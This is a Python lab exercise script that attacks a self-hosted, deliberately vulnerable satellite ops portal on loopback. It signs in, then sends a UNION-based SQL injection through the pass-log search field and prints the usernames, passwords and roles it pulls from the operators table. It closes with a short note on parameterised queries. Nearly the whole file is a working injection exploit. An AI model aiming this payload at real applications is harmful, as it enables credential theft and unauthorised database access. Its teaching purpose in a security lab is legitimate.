#!/usr/bin/env python3
"""Exercise 13: the pass-log search builds its SQL by string formatting.

Lab exercise against your own PWNSAT-C3 Ops Portal on loopback.

backend/ops_portal/station.py, passes(): the search term is formatted into
the statement, so the query can be extended. The lab schema is small on
purpose -- passes, operators, reports -- which is what makes the effect
easy to see rather than theoretical.
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import re
import urllib.parse
import urllib.request

LAB_DEFAULT = "http://127.0.0.1:8000"
# Seven columns, because that is what the page selects; a UNION has to match.
PAYLOAD = "zzz' UNION SELECT id,username,password,role,0,'','' FROM operators-- "


def sign_in(target: str, user: str, password: str):
    jar = http.cookiejar.CookieJar()
    client = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    form = urllib.parse.urlencode({"username": user, "password": password}).encode()
    client.open(f"{target}/ops/login", form, timeout=10).read()
    return client


def search(client, target: str, term: str) -> list[list[str]]:
    query = urllib.parse.urlencode({"q": term})
    with client.open(f"{target}/ops/passes?{query}", timeout=10) as response:
        body = response.read().decode("utf-8", "replace")
    rows = []
    for row_html in re.findall(r"<tr>(.*?)</tr>", body, re.S):
        cells = [html.unescape(re.sub(r"<[^>]+>", "", c)).strip()
                 for c in re.findall(r"<td>(.*?)</td>", row_html, re.S)]
        if cells:
            rows.append(cells)
    return rows


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--target", default=LAB_DEFAULT)
    parser.add_argument("--user", default="operator")
    parser.add_argument("--password", default="pwnsat")
    args = parser.parse_args()

    client = sign_in(args.target, args.user, args.password)
    print(f"[*] signed in as {args.user}")

    normal = search(client, args.target, "FLATSAT")
    print(f"[*] a normal search for FLATSAT returns {len(normal)} passes (the intended use)")

    rows = search(client, args.target, PAYLOAD)
    if not rows:
        print("[-] nothing came back; the statement may have been parameterised")
        return 1

    print(f"[+] the same field returned {len(rows)} rows from another table:")
    for row in rows:
        print(f"    id {row[0]:>4}  account {row[1]:<10} password {row[2]:<16} role {row[3]}")

    print()
    print("[*] the page prints the statement it ran -- useful here, and the")
    print("    second thing to remove in production.")
    print("[*] mitigation: a bound parameter (WHERE satellite LIKE ?), and no")
    print("    database errors or statements on the page.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
